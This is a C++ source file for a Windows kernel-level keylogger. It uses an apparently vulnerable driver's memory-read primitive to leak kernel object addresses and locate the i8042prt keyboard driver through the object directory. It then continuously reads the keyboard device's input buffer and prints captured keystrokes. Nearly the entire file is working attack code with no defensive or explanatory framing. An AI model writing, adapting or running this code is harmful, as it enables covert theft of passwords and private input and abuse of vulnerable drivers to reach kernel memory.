#include "global.h" // Assuming this holds your VulnerableDriver class


void CustomInitUnicodeString(PUNICODE_STRING DestinationString, PCWSTR SourceString) {
    SIZE_T destSize = lstrlenW(SourceString) * sizeof(WCHAR);
    DestinationString->Length = (USHORT)destSize;
    DestinationString->MaximumLength = (USHORT)destSize + sizeof(WCHAR);
    DestinationString->Buffer = (PWSTR)SourceString;
}

bool IsValidKernelPointer(UINT64 address) {
    return (address > 0xFFFF800000000000ull && address < 0xFFFFFFFFFFFFFFF0ull);
}



const char* GetKeyFromScanCode(unsigned short makeCode) {
    static const char* ScanCodeTable[128] = {
        nullptr, "[ESC]", "1", "2", "3", "4", "5", "6", "7", "8", "9", "0", "-", "=", "[BACKSPACE]\n", "[TAB]",
        "q", "w", "e", "r", "t", "y", "u", "i", "o", "p", "[", "]", "[ENTER]\n", "[CTRL]", "a", "s",
        "d", "f", "g", "h", "j", "k", "l", ";", "'", "`", "[L-SHIFT]", "\\", "z", "x", "c", "v",
        "b", "n", "m", ",", ".", "/", "[R-SHIFT]", "[PRTSC]", "[ALT]", " ", "[CAPS]"
    };

    if (makeCode < 128) {
        // these appear weird normally
        if (makeCode == 0x5B) return "[L-WIN]";
        if (makeCode == 0x5C) return "[R-WIN]";

        // return stuff idk
        return ScanCodeTable[makeCode] ? ScanCodeTable[makeCode] : "[?]";
    }

    return "[EXT]"; // keys i dont have
}


// heavily changed
UINT64 GetKernelObject(HANDLE h, VulnerableDriver* drv = nullptr) {
    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    if (!hNt) return 0;

    auto NtQuery = (pNtQuerySystemInformation)GetProcAddress(hNt, "NtQuerySystemInformation");
    if (!NtQuery) return 0;

    ULONG sz = 0x10000, rl;
    auto info = (SH_INFORMATION*)malloc(sz);
    if (!info) return 0;

    while (NtQuery(16, info, sz, &rl) == (NTSTATUS)0xC0000004) {
        auto temp = (SH_INFORMATION*)realloc(info, sz = rl);
        if (!temp) { free(info); return 0; }
        info = temp;
    }

    UINT64 addr = 0;
    DWORD pid = GetCurrentProcessId();
    for (ULONG i = 0; i < info->NumberOfHandles; i++) {
        if (info->Handles[i].UniqueProcessId == pid && (HANDLE)info->Handles[i].HandleValue == h) {
            addr = (UINT64)info->Handles[i].Object; break;
        }
    }
    free(info);

    if (addr && drv) {
        UINT64 dev = 0;
        drv->Read(&dev, addr + 0x8, 8);
        return dev;
    }
    return addr;
}

UINT64 FindDriverObjectDynamically(VulnerableDriver& driver, const kerneloffsets& offsets) {
    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    if (!hNt) return 0;

    auto pNtOpenDir = (PNtOpenDirectoryObject)GetProcAddress(hNt, "NtOpenDirectoryObject");
    if (!pNtOpenDir) return 0;

    HANDLE hDir = NULL; UNICODE_STRING dn; CustomInitUnicodeString(&dn, L"\\Driver");
    OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &dn, 0x40, NULL, NULL);

    if (pNtOpenDir(&hDir, 1, &oa) != 0) return 0;
    UINT64 dirPtr = GetKernelObject(hDir); CloseHandle(hDir);
    if (!dirPtr) return 0; //get handle and whatnot

    UINT64 i8042Obj = 0;
    for (int i = 0; i < 37; i++) {
        UINT64 entry = 0;
        driver.Read(&entry, dirPtr + (i * 8), 8);

        while (entry) {
            UINT64 obj = 0, namePtr = 0;
            driver.Read(&obj, entry + 8, 8);
            driver.Read(&namePtr, obj + 0x40, 8);

            if (namePtr) {
                UINT64 p1 = 0, p2 = 0;
                driver.Read(&p1, namePtr + 16, 8);
                driver.Read(&p2, namePtr + 24, 8);

                if (p1 == 0x0034003000380069ull && p2 == 0x0074007200700032ull) { //i forgot
                    i8042Obj = obj; break;
                }
            }
            driver.Read(&entry, entry, 8);
        }
        if (i8042Obj) break;
    }

    if (!i8042Obj) return 0;


    UINT64 target = 0;

    printf(" driver object (same as !drvobj i8042prt) :%llx\n", i8042Obj);

    driver.Read(&target, i8042Obj + 0x08, 8); // To Mouse
    printf(" mouse device: %llx\n", target);
    driver.Read(&target, target + 0x10, 8);   // To Keyboard
    printf(" keyboard device: %llx\n", target);
    driver.Read(&target, target + 0x40, 8);   // To Extension

    return target;
}

void RunHardwareDkomMonitor(VulnerableDriver& driver, const kerneloffsets& offsets) {
    UINT64 ext = FindDriverObjectDynamically(driver, offsets);
    printf("[+] drv extension of i8042prt: %llx \n", ext);
    if (!ext) return;

    UINT64 base = 0, data = 0, limit = 0;
    driver.Read(&base, ext + 0x368, 8);
    driver.Read(&data, ext + 0x370, 8);
    driver.Read(&limit, ext + 0x380, 8);
    printf("[+] base: %llx\n, [+] data: %llx \n [+] limit: %llx\n", base, data, limit);

    UINT64 last = data;
    while (true) {
        driver.Read(&data, ext + 0x370, 8);
        if (data != last && IsValidKernelPointer(data)) {
            while (last != data) {
                UINT64 chunk = 0;
                driver.Read(&chunk, last, 8);

                unsigned short make = (unsigned short)((chunk >> 16) & 0xFFFF);
                if (make != 0 && !((chunk >> 32) & 1))
                    printf("%s", GetKeyFromScanCode(make));

                last = (last + 12 >= limit) ? base : last + 12;
            }
        }
        Sleep(10);
    }
}